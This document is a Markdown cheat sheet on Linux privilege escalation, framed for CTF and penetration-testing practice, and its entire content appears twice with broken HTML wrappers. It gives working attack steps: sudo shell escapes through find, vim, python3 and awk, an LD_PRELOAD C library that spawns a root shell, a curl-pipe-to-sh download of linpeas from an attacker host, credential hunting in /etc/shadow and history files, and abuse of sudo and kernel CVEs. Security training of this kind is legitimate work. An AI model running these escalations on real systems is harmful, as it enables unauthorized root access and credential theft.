<div align="center">

<div align="center">

![Linux PrivEsc](https://img.shields.io/badge/MODULE-LINUX%20PRIVILEGE%20ESCALATION-9FEF00?style=for-the-badge&labelColor=141D2B)
![Focus](https://img.shields.io/badge/FOCUS-CTF%20%7C%20VAPT%20%7C%20BUG%20HUNTING-A4B1CD?style=for-the-badge&labelColor=141D2B)

</div>

```bash
┌──(www-data㉿target)-[/]
└─$ whoami && id
```

> **Goal:** Escalate from a low-privileged shell (`www-data`, `user`, etc.) to `root` by systematically enumerating system info, misconfigurations, automated scripts, kernel flaws, and `sudo` privileges.  
> **Primary Focus:** CTF (Hack The Box / TryHackMe) ➔ VAPT ➔ Bug Hunting.

---

## 📑 Table of Contents
- [01. Manual Enumeration](#01-manual-enumeration)
  - [System & OS Information](#system--os-information)
  - [User, Groups & Credentials](#user-groups--credentials)
  - [Running Processes (`ps`)](#running-processes-ps)
  - [Networking & Open Ports](#networking--open-ports)
  - [Basic to Advanced `find` Commands (CTF Goldmine)](#basic-to-advanced-find-commands-ctf-goldmine)
- [02. Automated Enumeration Scripts](#02-automated-enumeration-scripts)
- [03. Kernel Exploits](#03-kernel-exploits)
- [04. `sudo -l` Exploitation & Tricks](#04-sudo--l-exploitation--tricks)

---

## 01. Manual Enumeration

### System & OS Information
Start here to fingerprint the target machine, OS version, architecture, and kernel.

| Command | Description / What to Look For |
| :--- | :--- |
| `hostname` | Displays the machine's hostname (sometimes hints at the box theme, role, or domain). |
| `uname -a` | Full kernel info: kernel version, architecture (`x86_64` vs `i686`), hostname, and build date. |
| `cat /proc/version` | Detailed kernel version plus the GCC compiler version used to build it (useful when compiling exploits). |
| `cat /etc/issue` | Shows the OS/distribution banner (e.g., `Ubuntu 20.04.6 LTS`). |
| `cat /etc/*release` | More reliable OS release info if `/etc/issue` has been customized or wiped. |
| `env` | Prints environment variables. Look for leaked **API keys, passwords, tokens**, or interesting `PATH` entries. |

---

### User, Groups & Credentials
Understand who you are, what groups you belong to, and whether any credentials are sitting in plain sight.

| Command | Description / What to Look For |
| :--- | :--- |
| `id` | Current UID, GID, and **group memberships** (watch for `docker`, `lxd`, `adm`, `disk`, `video`, `sudo`, `shadow`). |
| `sudo -l` | Lists commands you can run with `sudo` (see [Section 04](#04-sudo--l-exploitation--tricks) for full exploitation tricks). |
| `cat /etc/passwd` | Lists all local users, UIDs, home directories, and default shells. Look for non-default users with `/bin/bash` or `/bin/sh`. |
| `cat /etc/shadow` | Stores hashed passwords. Usually root-only, **but** if readable (or writable) in a CTF/VAPT, crack hashes with `hashcat` or `john`. |
| `history` | Shows shell command history. Check for typed passwords, `ssh` strings, `mysql -u root -p`, or `curl` tokens. |
| `cat ~/.bash_history` | Manually read your history file (or another user's if readable). Also check `.zsh_history`, `.mysql_history`. |

> **CTF Tip:** Always check `/etc/passwd` for unexpected writable permissions (`ls -la /etc/passwd`). If writable, you can append a new UID `0` user directly.

---

### Running Processes (`ps`)
Seeing what runs as `root` helps uncover internal services, cron scripts, or processes with leaked CLI arguments.

```bash
ps -a          # Processes associated with the current terminal (excluding session leaders)
ps -axjf       # Full process tree (shows parent-child relationships clearly)
ps aux         # ALL running processes with user, CPU, memory, and full command arguments
ps aux | grep root   # Quick filter to spot root-owned services & custom scripts
```

**What to look for:**
* Custom Python/Bash/PHP scripts running as `root`.
* Passwords or tokens passed directly in command-line arguments.
* Internal services (e.g., MySQL, Redis, local web apps) bound to `127.0.0.1`.

---

### Networking & Open Ports
Identify interfaces, internal subnets (crucial for **pivoting** in HTB/VAPT), and services only listening locally.

```bash
ifconfig               # Network interfaces & IP addresses (legacy net-tools)
ip a                   # Modern alternative to ifconfig
ip route               # Routing table & default gateway (spot internal networks for pivoting)
```

#### Netstat Enumeration Commands
```bash
netstat -a             # All active connections and listening ports
netstat -at            # All TCP connections/ports
netstat -au            # All UDP connections/ports
netstat -l             # Only listening ports
netstat -s             # Network statistics by protocol
netstat -tp            # Active TCP connections with PID and program name
netstat -ano           # Numeric addresses/ports + timers (no slow DNS resolution)
netstat -tulpn         # BEST ALL-IN-ONE: TCP, UDP, Listening, PID/Program, Numeric
```

> **Quick CTF Rule:** If `netstat` is not installed on a minimal box, use the modern equivalent:
> ```bash
> ss -tulpn
> ```
> Always check for services listening on **`127.0.0.1`** (like port `3306`, `8080`, `5000`, `6379`)—these are hidden from your initial Nmap scan and often lead to privilege escalation via SSH port forwarding.

---

### Basic to Advanced `find` Commands (CTF Goldmine)
Master `find` to quickly hunt down SUID binaries, writable files, configs, and hidden flags. Always append `2>/dev/null` to suppress "Permission denied" noise.

#### Basic `find`
```bash
find / -name "user.txt" 2>/dev/null            # Find exact filename
find / -iname "*password*" 2>/dev/null         # Case-insensitive wildcard search
find / -name "*.conf" 2>/dev/null              # Find config files
find / -type d -name "backup" 2>/dev/null      # Find directories only
find / -type f -name "*.sh" 2>/dev/null        # Find files (scripts) only
```

#### SUID / SGID Binaries (Critical for PrivEsc)
```bash
find / -perm -u=s -type f 2>/dev/null          # Find all SUID files (runs as file owner, often root)
find / -perm -g=s -type f 2>/dev/null          # Find all SGID files
find / -perm -4000 -o -perm -2000 2>/dev/null  # Numeric equivalent (SUID or SGID)
```
> **Next Step:** Cross-reference any unusual binary against **[GTFOBins](https://gtfobins.github.io/)** (filter by **SUID**).

#### Writable Files & Directories
```bash
find / -writable -type d 2>/dev/null                     # World-writable directories (where you can upload/compile)
find / -perm -222 -type d 2>/dev/null                    # Same as above using numeric permissions
find / -perm -o w -type d 2>/dev/null                    # Directories writable by 'others'
find / -perm -o x -type d 2>/dev/null                    # Executable directories by 'others'
find / -writable ! -user $(whoami) -type f 2>/dev/null   # Files writable by you but owned by someone else
```

#### Advanced CTF Hunting
```bash
# Find files owned by a specific user (e.g., root or a service account)
find / -user root -perm -4000 -exec ls -ldb {} \; 2>/dev/null

# Find files modified in the last 10 minutes (great for spotting cron jobs!)
find / -mmin -10 2>/dev/null

# Find files modified in the last 1 day
find / -mtime -1 -type f 2>/dev/null

# Find files larger than 10MB (backups, databases, archives)
find / -type f -size +10M 2>/dev/null

# Find files containing a keyword inside their content
grep -rnw /var/www/ -e "password" 2>/dev/null
```

---

## 02. Automated Enumeration Scripts

When manual checks don't immediately reveal a path, transfer an automated script to `/tmp` or `/dev/shm` (RAM disk—usually writable and leaves fewer traces).

### Popular Scripts
| Script | OS | Purpose |
| :--- | :--- | :--- |
| **`linpeas.sh`** | Linux | Best all-in-one privilege escalation scanner. Color-codes findings (red/yellow = high probability of PrivEsc). |
| **`LinEnum.sh`** | Linux | Classic, lightweight Bash enumeration script. Good fallback if LinPEAS output feels too noisy. |
| **`linux-exploit-suggestor.sh` (LES)** | Linux | Checks the kernel version against a database of known kernel exploits. |
| **`pspy64` / `pspy32`** | Linux | Monitors running processes & **hidden cron jobs** in real time without needing root permissions. |
| **`winPEASx64.exe` / `.bat`** | Windows | Windows equivalent of LinPEAS (note: this file focuses on Linux, keep `winPEAS` in your toolkit for Windows targets). |

### How to Transfer & Run LinPEAS
**On your Kali attacker machine:**
```bash
python3 -m http.server 8000
```

**On the target Linux machine:**
```bash
cd /dev/shm
curl -L http://<YOUR-KALI-IP>:8000/linpeas.sh | sh
```
*(Or download it first, `chmod +x linpeas.sh`, and run `./linpeas.sh | tee /dev/shm/linpeas.txt` so you can search it cleanly.)*

> **VAPT & Bug Hunting Note:** In real-world authorized engagements, avoid running loud automated scripts blindly if EDR/AV monitoring is active. Prioritize manual checks first.

---

## 03. Kernel Exploits

If the system is running an outdated Linux kernel, a local privilege escalation (LPE) kernel exploit can give you instant `root`.

> **Golden Rule:** In **CTFs**, kernel exploits are great (and sometimes the intended path). In **VAPT/Production**, **always treat kernel exploits as a last resort**—a failed exploit can crash or kernel-panic a live client server.

### Step 1: Gather Kernel Info
```bash
uname -a
cat /proc/version
```
*Example output:* `Linux target 4.4.0-116-generic #140-Ubuntu SMP x86_64 GNU/Linux`

### Step 2: Search for Exploits
1. **Google Search:** Search the exact kernel version followed by `exploit` or `privesc`:
   ```text
   "Linux 4.4.0-116" privilege escalation exploit
   "Ubuntu 16.04" "4.4.0" local root exploit github
   ```
2. **SearchSploit (Local on Kali):**
   ```bash
   searchsploit linux kernel 4.4.0
   ```
3. **Automated Suggestion:** Run `linux-exploit-suggestor.sh` on the target to rank likely CVEs.

### Step 3: Classic Examples to Recognize
* **Dirty COW** (`CVE-2016-5195`) — Linux kernels 2.6.22 through 4.8.3
* **Dirty Pipe** (`CVE-2022-0847`) — Linux kernels 5.8 through 5.16.10
* **PwnKit** (`CVE-2021-4034`) — `pkexec` (polkit) local privilege escalation (works across many distros)

### Step 4: Compile & Run
Whenever possible, compile C exploits **on the target** (or match architecture on Kali if `gcc` is missing on the target):
```bash
gcc exploit.c -o exploit -pthread
chmod +x exploit
./exploit
```

---

## 04. `sudo -l` Exploitation & Tricks

Running `sudo -l` is one of the highest-value commands in any Linux CTF. It tells you which commands your current user can run as `root` (or another user)—sometimes without even needing a password (`NOPASSWD`).

### Reading `sudo -l` Output
```text
User www-data may run the following commands on target:
    (root) NOPASSWD: /usr/bin/find
    (ALL : ALL) NOPASSWD: /usr/bin/vim
```
* **`(root)`** = Runs as `root`.
* **`NOPASSWD:`** = No password required.

### Core Tricks (Basic to Advanced)

#### 1. GTFOBins Escape
Whenever a standard binary (`vim`, `less`, `more`, `find`, `awk`, `python3`, `nmap`, `tar`, `zip`, `perl`, `bash`) appears in `sudo -l`, check **[GTFOBins](https://gtfobins.github.io/)** under the **Sudo** section.

```bash
# Example: sudo find
sudo find . -exec /bin/sh \; -quit

# Example: sudo vim
sudo vim -c ':!/bin/sh'

# Example: sudo python3
sudo python3 -c 'import os; os.system("/bin/sh")'

# Example: sudo awk
sudo awk 'BEGIN {system("/bin/sh")}'
```

#### 2. Wildcard Injection
If `sudo -l` allows a script or binary using a wildcard (`*`), e.g. `sudo /usr/bin/tar -cf /backups/backup.tar *`, you can create specially named files that `tar` interprets as command-line flags to execute your script as `root`.

#### 3. `LD_PRELOAD` Exploitation
Look at the `Matching Defaults entries` line at the top of `sudo -l`. If you see:
```text
env_keep+=LD_PRELOAD
```
You can compile a tiny shared library (`.so`) that spawns a root shell, then run **any** allowed `sudo` binary with `LD_PRELOAD`:

```c
// shell.c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```
```bash
gcc -fPIC -shared -o /tmp/shell.so shell.c -nostartfiles
sudo LD_PRELOAD=/tmp/shell.so <ALLOWED_BINARY>
```

#### 4. Abusing `sudo` Version Vulnerabilities
Always check the installed `sudo` version with:
```bash
sudo -V
```
If it's vulnerable (e.g., **Baron Samedit `CVE-2021-3156`** on `sudo` 1.8.2–1.8.31p2 and 1.9.0–1.9.5p1, or **`CVE-2019-14287`** where `sudo -u#-1 /bin/bash` bypasses `(ALL, !root)` rules), you can escalate straight to `root`.

#### 5. Writable Script in `sudo -l`
If `sudo -l` lets you run a custom script (e.g., `sudo /opt/scripts/backup.sh`), check its permissions:
```bash
ls -la /opt/scripts/backup.sh
```
* If you can edit it, add `/bin/bash -p` and run it with `sudo`.
* If it calls another script or command **without a full path** (e.g., `curl` instead of `/usr/bin/curl`), check if you can abuse `$PATH` hijacking.

---

<div align="center">

![Footer](https://img.shields.io/badge/ENUMERATE%20HARDER-9FEF00?style=flat-square&labelColor=141D2B)
![Repo](https://img.shields.io/badge/BACK%20TO-README.md-A4B1CD?style=flat-square&labelColor=141D2B)

</div>
![Linux PrivEsc](https://img.shields.io/badge/MODULE-LINUX%20PRIVILEGE%20ESCALATION-9FEF00?style=for-the-badge&labelColor=141D2B)
![Focus](https://img.shields.io/badge/FOCUS-CTF%20%7C%20VAPT%20%7C%20BUG%20HUNTING-A4B1CD?style=for-the-badge&labelColor=141D2B)

</div>

```bash
┌──(www-data㉿target)-[/]
└─$ whoami && id
```

> **Goal:** Escalate from a low-privileged shell (`www-data`, `user`, etc.) to `root` by systematically enumerating system info, misconfigurations, automated scripts, kernel flaws, and `sudo` privileges.  
> **Primary Focus:** CTF (Hack The Box / TryHackMe) ➔ VAPT ➔ Bug Hunting.

---

## 📑 Table of Contents
- [01. Manual Enumeration](#01-manual-enumeration)
  - [System & OS Information](#system--os-information)
  - [User, Groups & Credentials](#user-groups--credentials)
  - [Running Processes (`ps`)](#running-processes-ps)
  - [Networking & Open Ports](#networking--open-ports)
  - [Basic to Advanced `find` Commands (CTF Goldmine)](#basic-to-advanced-find-commands-ctf-goldmine)
- [02. Automated Enumeration Scripts](#02-automated-enumeration-scripts)
- [03. Kernel Exploits](#03-kernel-exploits)
- [04. `sudo -l` Exploitation & Tricks](#04-sudo--l-exploitation--tricks)

---

## 01. Manual Enumeration

### System & OS Information
Start here to fingerprint the target machine, OS version, architecture, and kernel.

| Command | Description / What to Look For |
| :--- | :--- |
| `hostname` | Displays the machine's hostname (sometimes hints at the box theme, role, or domain). |
| `uname -a` | Full kernel info: kernel version, architecture (`x86_64` vs `i686`), hostname, and build date. |
| `cat /proc/version` | Detailed kernel version plus the GCC compiler version used to build it (useful when compiling exploits). |
| `cat /etc/issue` | Shows the OS/distribution banner (e.g., `Ubuntu 20.04.6 LTS`). |
| `cat /etc/*release` | More reliable OS release info if `/etc/issue` has been customized or wiped. |
| `env` | Prints environment variables. Look for leaked **API keys, passwords, tokens**, or interesting `PATH` entries. |

---

### User, Groups & Credentials
Understand who you are, what groups you belong to, and whether any credentials are sitting in plain sight.

| Command | Description / What to Look For |
| :--- | :--- |
| `id` | Current UID, GID, and **group memberships** (watch for `docker`, `lxd`, `adm`, `disk`, `video`, `sudo`, `shadow`). |
| `sudo -l` | Lists commands you can run with `sudo` (see [Section 04](#04-sudo--l-exploitation--tricks) for full exploitation tricks). |
| `cat /etc/passwd` | Lists all local users, UIDs, home directories, and default shells. Look for non-default users with `/bin/bash` or `/bin/sh`. |
| `cat /etc/shadow` | Stores hashed passwords. Usually root-only, **but** if readable (or writable) in a CTF/VAPT, crack hashes with `hashcat` or `john`. |
| `history` | Shows shell command history. Check for typed passwords, `ssh` strings, `mysql -u root -p`, or `curl` tokens. |
| `cat ~/.bash_history` | Manually read your history file (or another user's if readable). Also check `.zsh_history`, `.mysql_history`. |

> **CTF Tip:** Always check `/etc/passwd` for unexpected writable permissions (`ls -la /etc/passwd`). If writable, you can append a new UID `0` user directly.

---

### Running Processes (`ps`)
Seeing what runs as `root` helps uncover internal services, cron scripts, or processes with leaked CLI arguments.

```bash
ps -a          # Processes associated with the current terminal (excluding session leaders)
ps -axjf       # Full process tree (shows parent-child relationships clearly)
ps aux         # ALL running processes with user, CPU, memory, and full command arguments
ps aux | grep root   # Quick filter to spot root-owned services & custom scripts
```

**What to look for:**
* Custom Python/Bash/PHP scripts running as `root`.
* Passwords or tokens passed directly in command-line arguments.
* Internal services (e.g., MySQL, Redis, local web apps) bound to `127.0.0.1`.

---

### Networking & Open Ports
Identify interfaces, internal subnets (crucial for **pivoting** in HTB/VAPT), and services only listening locally.

```bash
ifconfig               # Network interfaces & IP addresses (legacy net-tools)
ip a                   # Modern alternative to ifconfig
ip route               # Routing table & default gateway (spot internal networks for pivoting)
```

#### Netstat Enumeration Commands
```bash
netstat -a             # All active connections and listening ports
netstat -at            # All TCP connections/ports
netstat -au            # All UDP connections/ports
netstat -l             # Only listening ports
netstat -s             # Network statistics by protocol
netstat -tp            # Active TCP connections with PID and program name
netstat -ano           # Numeric addresses/ports + timers (no slow DNS resolution)
netstat -tulpn         # BEST ALL-IN-ONE: TCP, UDP, Listening, PID/Program, Numeric
```

> **Quick CTF Rule:** If `netstat` is not installed on a minimal box, use the modern equivalent:
> ```bash
> ss -tulpn
> ```
> Always check for services listening on **`127.0.0.1`** (like port `3306`, `8080`, `5000`, `6379`)—these are hidden from your initial Nmap scan and often lead to privilege escalation via SSH port forwarding.

---

### Basic to Advanced `find` Commands (CTF Goldmine)
Master `find` to quickly hunt down SUID binaries, writable files, configs, and hidden flags. Always append `2>/dev/null` to suppress "Permission denied" noise.

#### Basic `find`
```bash
find / -name "user.txt" 2>/dev/null            # Find exact filename
find / -iname "*password*" 2>/dev/null         # Case-insensitive wildcard search
find / -name "*.conf" 2>/dev/null              # Find config files
find / -type d -name "backup" 2>/dev/null      # Find directories only
find / -type f -name "*.sh" 2>/dev/null        # Find files (scripts) only
```

#### SUID / SGID Binaries (Critical for PrivEsc)
```bash
find / -perm -u=s -type f 2>/dev/null          # Find all SUID files (runs as file owner, often root)
find / -perm -g=s -type f 2>/dev/null          # Find all SGID files
find / -perm -4000 -o -perm -2000 2>/dev/null  # Numeric equivalent (SUID or SGID)
```
> **Next Step:** Cross-reference any unusual binary against **[GTFOBins](https://gtfobins.github.io/)** (filter by **SUID**).

#### Writable Files & Directories
```bash
find / -writable -type d 2>/dev/null                     # World-writable directories (where you can upload/compile)
find / -perm -222 -type d 2>/dev/null                    # Same as above using numeric permissions
find / -perm -o w -type d 2>/dev/null                    # Directories writable by 'others'
find / -perm -o x -type d 2>/dev/null                    # Executable directories by 'others'
find / -writable ! -user $(whoami) -type f 2>/dev/null   # Files writable by you but owned by someone else
```

#### Advanced CTF Hunting
```bash
# Find files owned by a specific user (e.g., root or a service account)
find / -user root -perm -4000 -exec ls -ldb {} \; 2>/dev/null

# Find files modified in the last 10 minutes (great for spotting cron jobs!)
find / -mmin -10 2>/dev/null

# Find files modified in the last 1 day
find / -mtime -1 -type f 2>/dev/null

# Find files larger than 10MB (backups, databases, archives)
find / -type f -size +10M 2>/dev/null

# Find files containing a keyword inside their content
grep -rnw /var/www/ -e "password" 2>/dev/null
```

---

## 02. Automated Enumeration Scripts

When manual checks don't immediately reveal a path, transfer an automated script to `/tmp` or `/dev/shm` (RAM disk—usually writable and leaves fewer traces).

### Popular Scripts
| Script | OS | Purpose |
| :--- | :--- | :--- |
| **`linpeas.sh`** | Linux | Best all-in-one privilege escalation scanner. Color-codes findings (red/yellow = high probability of PrivEsc). |
| **`LinEnum.sh`** | Linux | Classic, lightweight Bash enumeration script. Good fallback if LinPEAS output feels too noisy. |
| **`linux-exploit-suggestor.sh` (LES)** | Linux | Checks the kernel version against a database of known kernel exploits. |
| **`pspy64` / `pspy32`** | Linux | Monitors running processes & **hidden cron jobs** in real time without needing root permissions. |
| **`winPEASx64.exe` / `.bat`** | Windows | Windows equivalent of LinPEAS (note: this file focuses on Linux, keep `winPEAS` in your toolkit for Windows targets). |

### How to Transfer & Run LinPEAS
**On your Kali attacker machine:**
```bash
python3 -m http.server 8000
```

**On the target Linux machine:**
```bash
cd /dev/shm
curl -L http://<YOUR-KALI-IP>:8000/linpeas.sh | sh
```
*(Or download it first, `chmod +x linpeas.sh`, and run `./linpeas.sh | tee /dev/shm/linpeas.txt` so you can search it cleanly.)*

> **VAPT & Bug Hunting Note:** In real-world authorized engagements, avoid running loud automated scripts blindly if EDR/AV monitoring is active. Prioritize manual checks first.

---

## 03. Kernel Exploits

If the system is running an outdated Linux kernel, a local privilege escalation (LPE) kernel exploit can give you instant `root`.

> **Golden Rule:** In **CTFs**, kernel exploits are great (and sometimes the intended path). In **VAPT/Production**, **always treat kernel exploits as a last resort**—a failed exploit can crash or kernel-panic a live client server.

### Step 1: Gather Kernel Info
```bash
uname -a
cat /proc/version
```
*Example output:* `Linux target 4.4.0-116-generic #140-Ubuntu SMP x86_64 GNU/Linux`

### Step 2: Search for Exploits
1. **Google Search:** Search the exact kernel version followed by `exploit` or `privesc`:
   ```text
   "Linux 4.4.0-116" privilege escalation exploit
   "Ubuntu 16.04" "4.4.0" local root exploit github
   ```
2. **SearchSploit (Local on Kali):**
   ```bash
   searchsploit linux kernel 4.4.0
   ```
3. **Automated Suggestion:** Run `linux-exploit-suggestor.sh` on the target to rank likely CVEs.

### Step 3: Classic Examples to Recognize
* **Dirty COW** (`CVE-2016-5195`) — Linux kernels 2.6.22 through 4.8.3
* **Dirty Pipe** (`CVE-2022-0847`) — Linux kernels 5.8 through 5.16.10
* **PwnKit** (`CVE-2021-4034`) — `pkexec` (polkit) local privilege escalation (works across many distros)

### Step 4: Compile & Run
Whenever possible, compile C exploits **on the target** (or match architecture on Kali if `gcc` is missing on the target):
```bash
gcc exploit.c -o exploit -pthread
chmod +x exploit
./exploit
```

---

## 04. `sudo -l` Exploitation & Tricks

Running `sudo -l` is one of the highest-value commands in any Linux CTF. It tells you which commands your current user can run as `root` (or another user)—sometimes without even needing a password (`NOPASSWD`).

### Reading `sudo -l` Output
```text
User www-data may run the following commands on target:
    (root) NOPASSWD: /usr/bin/find
    (ALL : ALL) NOPASSWD: /usr/bin/vim
```
* **`(root)`** = Runs as `root`.
* **`NOPASSWD:`** = No password required.

### Core Tricks (Basic to Advanced)

#### 1. GTFOBins Escape
Whenever a standard binary (`vim`, `less`, `more`, `find`, `awk`, `python3`, `nmap`, `tar`, `zip`, `perl`, `bash`) appears in `sudo -l`, check **[GTFOBins](https://gtfobins.github.io/)** under the **Sudo** section.

```bash
# Example: sudo find
sudo find . -exec /bin/sh \; -quit

# Example: sudo vim
sudo vim -c ':!/bin/sh'

# Example: sudo python3
sudo python3 -c 'import os; os.system("/bin/sh")'

# Example: sudo awk
sudo awk 'BEGIN {system("/bin/sh")}'
```

#### 2. Wildcard Injection
If `sudo -l` allows a script or binary using a wildcard (`*`), e.g. `sudo /usr/bin/tar -cf /backups/backup.tar *`, you can create specially named files that `tar` interprets as command-line flags to execute your script as `root`.

#### 3. `LD_PRELOAD` Exploitation
Look at the `Matching Defaults entries` line at the top of `sudo -l`. If you see:
```text
env_keep+=LD_PRELOAD
```
You can compile a tiny shared library (`.so`) that spawns a root shell, then run **any** allowed `sudo` binary with `LD_PRELOAD`:

```c
// shell.c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```
```bash
gcc -fPIC -shared -o /tmp/shell.so shell.c -nostartfiles
sudo LD_PRELOAD=/tmp/shell.so <ALLOWED_BINARY>
```

#### 4. Abusing `sudo` Version Vulnerabilities
Always check the installed `sudo` version with:
```bash
sudo -V
```
If it's vulnerable (e.g., **Baron Samedit `CVE-2021-3156`** on `sudo` 1.8.2–1.8.31p2 and 1.9.0–1.9.5p1, or **`CVE-2019-14287`** where `sudo -u#-1 /bin/bash` bypasses `(ALL, !root)` rules), you can escalate straight to `root`.

#### 5. Writable Script in `sudo -l`
If `sudo -l` lets you run a custom script (e.g., `sudo /opt/scripts/backup.sh`), check its permissions:
```bash
ls -la /opt/scripts/backup.sh
```
* If you can edit it, add `/bin/bash -p` and run it with `sudo`.
* If it calls another script or command **without a full path** (e.g., `curl` instead of `/usr/bin/curl`), check if you can abuse `$PATH` hijacking.

---

<div align="center">

![Footer](https://img.shields.io/badge/ENUMERATE%20HARDER-9FEF00?style=flat-square&labelColor=141D2B)
![Repo](https://img.shields.io/badge/BACK%20TO-README.md-A4B1CD?style=flat-square&labelColor=141D2B)

</div>
